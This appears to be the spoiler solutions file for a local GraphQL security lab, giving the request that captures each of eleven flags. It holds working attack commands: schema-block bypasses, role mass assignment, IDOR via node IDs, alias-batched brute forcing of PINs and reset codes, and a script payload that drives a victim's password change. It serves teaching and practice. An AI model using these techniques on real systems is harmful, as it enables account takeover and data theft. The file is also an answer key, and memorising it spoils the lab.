# Solutions · GraphQL (Longwave)

Spoilers. Flags are random for every new container, so this file shows the request that gets
each one. `tests/solve.py` does the same over HTTP.

App: `http://127.0.0.1:8400` · Exploit server: `http://localhost:8401`

Run this once. It moves to a scratch folder, where the cookie files of the later steps are
written.

```bash
B=http://127.0.0.1:8400; E=http://localhost:8401
cd "$(mktemp -d)"
q() { printf '%s' "$2" | python3 -c 'import json, sys; print(json.dumps({"query": sys.stdin.read()}))' | curl -s "$B$1" -H 'Content-Type: application/json' -d @- "${@:3}"; }
flag() { grep -o 'FLAG{[^}]*}'; }
```

`q API QUERY` sends a query to one of the three APIs, with any curl options after it. `flag`
keeps the flag of whatever is piped into it.

| # | Challenge | API | What gets it |
|---|-----------|-----|--------------|
| 1 | What the site never asks | site | introspection, then `greenRoom` |
| 2 | More than the page shows | site | `keyFob`, a field of Presenter the page does not ask for |
| 3 | The hour that has not gone out | site | `episode(number: 43)`, the gap in the numbers |
| 4 | A closed schema | archive | `__type` where `__schema` is blocked |
| 5 | Did you mean | studio | a misspelt field, corrected by the error |
| 6 | A role of your choosing | site | `role: PRODUCER` in the input of `register` |
| 7 | Two doors to the same card | site | `node(id:)` instead of `listener(id:)` |
| 8 | Five tries a minute | studio | ten thousand aliases in one request |
| 9 | Somebody else's password | site | `updateListener` with Hester's id |
| 10 | A link for Dolores | site | `changePassword` in the address, followed by Dolores |
| 11 | The transmitter key | studio | suggestions, aliases and `station { transmitter }` |

---

## 1 · What the site never asks

```bash
q /graphql '{ __schema { queryType { fields { name description } } } }'
q /graphql '{ greenRoom { notice } }' | flag
```

Of the fields in that list, `greenRoom` is the one that appears nowhere in `/assets/app.js`.

## 2 · More than the page shows

```bash
q /graphql '{ __type(name: "Presenter") { fields { name description } } }'
q /graphql '{ presenters { name keyFob } }' | flag
```

## 3 · The hour that has not gone out

```bash
q /graphql '{ shows { title episodes { number } } }'
q /graphql '{ episode(number: 43) { title published notes } }' | flag
```

The numbers run from 31 to 46 and 43 is missing. `Show.episodes` only returns what has gone
out; `episode(number:)` returns whatever has that number.

## 4 · A closed schema

```bash
q /archive/graphql '{ __schema { queryType { name } } }'
q /archive/graphql '{ __type(name: "Query") { fields { name } } }'
q /archive/graphql '{ withdrawnTapes { label year reason } }' | flag
```

The first request is refused with a 403 before the engine sees it: the lock is a search for
the word `__schema` in the text of the request. `__type` is not that word. Neither is
`\u005f\u005fschema`, which the JSON parser turns back into it afterwards:

```bash
curl -s "$B/archive/graphql" -H 'Content-Type: application/json' -d '{"query": "{ \u005f\u005fschema { queryType { fields { name } } } }"}'
```

## 5 · Did you mean

```bash
q /studio/graphql '{ secret }'
q /studio/graphql '{ secrets }'
q /studio/graphql '{ secrets { nam valu } }'
q /studio/graphql '{ secrets { name value } }' | flag
```

Here `__schema` and `__type` are refused by the engine itself. Its other errors make up for
it: `Did you mean "secrets"?`, then `must have a sub selection`, then `Did you mean "name"?`
and `"value"?`.

## 6 · A role of your choosing

```bash
q /graphql '{ __type(name: "RegisterInput") { inputFields { name } } }'
q /graphql "mutation { register(input: {username: \"me$RANDOM\", password: \"Sunday-2026x\", role: PRODUCER}) { listener { role } } }" -c producer.txt
q /graphql '{ runningOrder }' -b producer.txt | flag
```

## 7 · Two doors to the same card

```bash
q /graphql '{ dedications { from { id username } } }'
printf 'TGlzdGVuZXI6Mg==' | base64 --decode
q /graphql '{ node(id: "TGlzdGVuZXI6Mg==") { ... on Listener { username cardNote } } }' | flag
```

Quill's id is `Listener:2` in base64. `listener(id:)` checks whose card it is; `node(id:)`
returns the same card and checks nothing. So does the wall itself:
`{ dedications { from { username cardNote } } }`.

## 8 · Five tries a minute

```bash
Q="mutation { $(for n in $(seq -w 0 9999); do printf 'a%s: openDoor(pin: "%s") { open note } ' "$n" "$n"; done) }"
q /studio/graphql "$Q" | flag
```

The keypad counts requests. This is one request that presses it ten thousand times, each
press under its own alias (`a0000`, `a0001`…). If the keypad says to wait, five requests
have already been used in this minute: wait and send it again.

## 9 · Somebody else's password

```bash
q /graphql "mutation { register(input: {username: \"me$RANDOM\", password: \"Sunday-2026x\"}) { listener { id } } }" -c me.txt
q /graphql 'mutation { updateListener(id: "TGlzdGVuZXI6MQ==", input: {password: "Sunday-2026x"}) { username } }' -b me.txt
q /graphql 'mutation { login(username: "hester", password: "Sunday-2026x") { token } }' -c hester.txt
q /graphql '{ inbox { subject body } }' -b hester.txt | flag
```

`TGlzdGVuZXI6MQ==` is `Listener:1`, Hester. `updateListener` wants a session and never asks
whose card it is changing. The same request for Quill or Dolores is refused: producers were
fixed.

## 10 · A link for Dolores

```bash
curl -s -o /dev/null "$E/_/save" -d 'path=/dedication' --data-urlencode "body=<script>location = '$B/graphql?query=' + encodeURIComponent('mutation { changePassword(newPassword: \"Sunday-2026x\") }')</script>"
curl -s -o /dev/null "$E/_/deliver" -d 'victim=dolores' -d 'path=/dedication'
sleep 8
q /graphql 'mutation { login(username: "dolores", password: "Sunday-2026x") { token } }' -c dolores.txt
q /graphql '{ inbox { subject body } }' -b dolores.txt | flag
```

`/graphql` takes a query in the address, and a mutation is a query to it. Dolores's cookie
is `SameSite=Lax`, which a cross-site form would not carry and a followed link does. The
page on the exploit server sends her browser to the link; `changePassword` does not ask for
the old password.

## 11 · The transmitter key

```bash
q /studio/graphql 'mutation { forgetPassword }'
q /studio/graphql 'mutation { resetPassword }'
q /studio/graphql 'mutation { forgotPassword(username: "ines") }'
Q="mutation { $(for n in $(seq -w 0 9999); do printf 'a%s: resetPassword(username: "ines", code: "%s", newPassword: "Sunday-2026x") { ok } ' "$n" "$n"; done) }"
q /studio/graphql "$Q" | grep -o '"a[0-9]*":{"ok":true}'
q /studio/graphql 'mutation { login(username: "ines", password: "Sunday-2026x") { staff { name role } } }' -c ines.txt
q /studio/graphql '{ transmitter { key } }' -b ines.txt
q /studio/graphql '{ station { transmiter } }' -b ines.txt
q /studio/graphql '{ station { transmitter { site key } } }' -b ines.txt | flag
```

Three things the lab has already shown, on an API that describes nothing. The errors give
away `forgotPassword` and `resetPassword` with their arguments. The code has four digits and
three tries, and a try is a request: one request carries all ten thousand. As Ines,
`transmitter` is still for engineers only, but a station has a transmitter too, and that
field only asks for somebody from the staff.
